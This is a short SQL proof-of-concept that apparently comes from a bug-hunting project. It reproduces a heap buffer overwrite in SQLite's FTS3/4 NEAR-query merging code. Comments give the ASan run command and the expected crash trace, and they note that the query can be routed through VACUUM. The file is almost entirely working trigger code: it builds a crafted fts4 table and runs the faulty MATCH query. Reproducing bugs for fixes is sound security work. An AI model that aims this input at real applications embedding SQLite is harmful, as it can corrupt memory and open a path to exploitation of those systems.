-- OSS-Scanner bug 15 (fix b9551f9346, 2026-12-18, after 3.55.0): FTS3/4 deferred-token
-- phrase at EOF treated as a match -> buffer overwrite in fts3PoslistPhraseMerge (via NEAR trim).
-- Pure SQL, read-only MATCH path (can be smuggled through VACUUM's execSql SELECT).
-- Run with 3.53.0 exact ASan:
--   sqlite3_353_exact_asan :memory: < pocs/05_fts3_bug15_defer_overflow.sql
-- Expected on 3.53.0: ASan heap-buffer-overflow WRITE of size 1, 0 bytes after a 16-byte
--   region: sqlite3Fts3PutVarint <- fts3PutDeltaVarint <- fts3PoslistPhraseMerge <-
--   fts3PoslistNearMerge <- fts3EvalNearTrim <- fts3EvalNearTest.
CREATE VIRTUAL TABLE t4 USING fts4(a, order=asc);
INSERT INTO t4(docid, a) VALUES(0, 'rare common zz');
INSERT INTO t4(docid, a) VALUES(5,
  'rare' || replace(hex(zeroblob(300)),'00',' longw')
         || replace(hex(zeroblob(400)),'00',' pad') || ' common single');
INSERT INTO t4(docid, a) VALUES(10, 'rare common zz');
WITH RECURSIVE c(i) AS (SELECT 11 UNION ALL SELECT i+1 FROM c WHERE i<2000)
  INSERT INTO t4(docid, a) SELECT i, 'common xa xb xc' FROM c;
SELECT docid FROM t4 WHERE t4 MATCH 'longw NEAR/350 common OR rare' ORDER BY docid DESC;
